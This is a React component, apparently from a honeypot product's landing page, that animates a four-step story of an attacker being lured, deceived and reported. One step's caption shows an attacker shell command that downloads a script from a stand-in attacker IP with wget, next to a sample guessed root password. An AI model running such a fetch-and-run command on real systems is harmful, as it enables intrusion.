"use client";

import { useRef, useState, useSyncExternalStore } from "react";
import { useReducedMotion } from "@/lib/use-media-query";
import { gsap, ScrollSmoother, type ScrollTrigger, useGSAP } from "@/lib/gsap";
import { cn } from "@/lib/utils";
import { sceneState } from "./scene/scene-state";

const STEPS = [
  {
    title: "Lure",
    body: "A sensor looks like an ordinary server with SSH and a web login. Nobody has a reason to connect to it, so every visit is worth your attention.",
    meta: "web-01  ·  ssh 22  ·  http 80",
  },
  {
    title: "Connect",
    body: "Someone scanning the network finds the decoy and starts guessing passwords. They spend their time there instead of on a server that matters.",
    meta: "203.0.113.7  ·  root / 123456  ·  login failed",
  },
  {
    title: "Deceive",
    body: "A guess works, and they get a shell on a machine that does not exist. The files and commands look real. Nothing they type runs on your host.",
    meta: "root@web-01:~#  wget http://203.0.113.7/x.sh",
  },
  {
    title: "Report",
    body: "Logins, commands and downloads reach your dashboard within seconds, matched to MITRE ATT&CK techniques with the indicators ready to copy.",
    meta: "T1105 ingress tool transfer  ·  2 indicators  ·  alert sent",
  },
];

const subscribeNoop = () => () => {};

export function HowItWorks() {
  const section = useRef<HTMLElement>(null);
  const story = useRef<ScrollTrigger>(null);
  const [active, setActive] = useState(0);
  const reduce = useReducedMotion();
  // Static list on the server and under reduced motion; pinned story after hydration.
  const hydrated = useSyncExternalStore(subscribeNoop, () => true, () => false);
  const pinned = hydrated && reduce === false;

  useGSAP(
    () => {
      if (!pinned) return;
      const root = section.current!;
      const steps = gsap.utils.toArray<HTMLElement>("[data-step]");
      const bars = gsap.utils.toArray<HTMLElement>("[data-bar]");
      const n = steps.length;

      gsap.set(steps.slice(1), { autoAlpha: 0, y: 24 });

      const tl = gsap.timeline({
        scrollTrigger: {
          trigger: root,
          start: "top top",
          end: "+=400%",
          pin: true,
          scrub: 0.6,
          anticipatePin: 1,
          onUpdate: (self) => {
            sceneState.story = self.progress;
            setActive(Math.min(n - 1, Math.floor(self.progress * n)));
          },
          onLeave: () => {
            sceneState.story = 1;
          },
          onLeaveBack: () => {
            sceneState.story = 0;
          },
        },
      });

      story.current = tl.scrollTrigger!;

      // Each stage owns a quarter of the scroll; copy swaps at the boundary.
      for (let i = 1; i < n; i++) {
        const at = i / n;
        tl.to(steps[i - 1], { autoAlpha: 0, y: -24, duration: 0.04, ease: "power2.in" }, at - 0.02)
          .to(steps[i], { autoAlpha: 1, y: 0, duration: 0.05, ease: "power2.out" }, at);
      }
      bars.forEach((bar, i) => {
        tl.fromTo(bar, { scaleX: 0 }, { scaleX: 1, duration: 1 / n, ease: "none" }, i / n);
      });
      // Keep the timeline exactly 1 unit long so positions map to progress.
      tl.to({}, { duration: 0 }, 1);
    },
    { scope: section, dependencies: [pinned], revertOnUpdate: true },
  );

  const goTo = (i: number) => {
    const st = story.current;
    if (st) ScrollSmoother.get()?.scrollTo(st.start + ((i + 0.5) / STEPS.length) * (st.end - st.start), true);
  };

  return (
    <section
      ref={section}
      aria-labelledby="how-title"
      className={cn("relative", pinned && "min-h-dvh")}
    >
      {pinned && (
        <div
          aria-hidden="true"
          className="pointer-events-none absolute inset-y-0 left-0 -z-10 hidden w-[55%] bg-gradient-to-r from-bg/90 from-70% to-bg/0 lg:block"
        />
      )}
      <div
        className={cn(
          "mx-auto grid max-w-[1200px] gap-10 px-6 lg:grid-cols-12",
          pinned ? "min-h-dvh content-end pb-16 lg:content-center lg:py-0" : "py-[clamp(4rem,8vw,7rem)]",
        )}
      >
        <div className={cn("lg:col-span-5", pinned && "relative")}>
          {pinned && (
            <div
              aria-hidden="true"
              className="pointer-events-none absolute -inset-x-6 -inset-y-16 -z-10 bg-gradient-to-t from-bg via-bg/90 via-85% to-bg/0 lg:hidden"
            />
          )}
          <h2
            id="how-title"
            className="text-display text-[clamp(1.75rem,3.2vw,2.5rem)] leading-[1.1] font-semibold tracking-[-0.015em] text-ink"
          >
            What happens when someone connects
          </h2>
          <p className="mt-4 max-w-[46ch] text-base text-ink-muted">
            The attacker sees a server. You see everything they do on it.
          </p>

          {pinned ? (
            <>
              <ol className="relative mt-10 grid">
                {STEPS.map((step, i) => (
                  <li
                    key={step.title}
                    data-step
                    className="col-start-1 row-start-1 grid grid-cols-[3rem_1fr] gap-4"
                  >
                    <span className="font-mono text-sm text-ink-subtle">0{i + 1}</span>
                    <div>
                      <h3 className="text-lg font-medium text-ink">{step.title}</h3>
                      <p className="mt-2 max-w-[52ch] text-base text-ink-muted">{step.body}</p>
                      <p className="mt-4 font-mono text-xs text-ink-subtle">{step.meta}</p>
                    </div>
                  </li>
                ))}
              </ol>
              <div className="mt-10 grid grid-cols-4 gap-2">
                {STEPS.map((step, i) => (
                  <button
                    key={step.title}
                    type="button"
                    onClick={() => goTo(i)}
                    aria-current={active === i ? "step" : undefined}
                    className="group flex flex-col gap-2 rounded-control py-2 text-left text-sm text-ink-subtle transition-[color] duration-150 hover:text-ink aria-[current=step]:text-ink"
                  >
                    <span className="block h-0.5 w-full bg-border-strong transition-[background-color] duration-150 group-hover:bg-ink-subtle">
                      <span data-bar className="block h-full origin-left bg-accent" />
                    </span>
                    {step.title}
                  </button>
                ))}
              </div>
            </>
          ) : (
            <ol className="mt-10">
              {STEPS.map((step, i) => (
                <li key={step.title} className="grid grid-cols-[3rem_1fr] gap-4 border-t py-8 last:border-b">
                  <span className="font-mono text-sm text-ink-subtle">0{i + 1}</span>
                  <div>
                    <h3 className="text-lg font-medium text-ink">{step.title}</h3>
                    <p className="mt-2 max-w-[60ch] text-base text-ink-muted">{step.body}</p>
                    <p className="mt-4 font-mono text-xs text-ink-subtle">{step.meta}</p>
                  </div>
                </li>
              ))}
            </ol>
          )}
        </div>
        <div className="hidden lg:col-span-7 lg:block" aria-hidden="true" />
      </div>
    </section>
  );
}
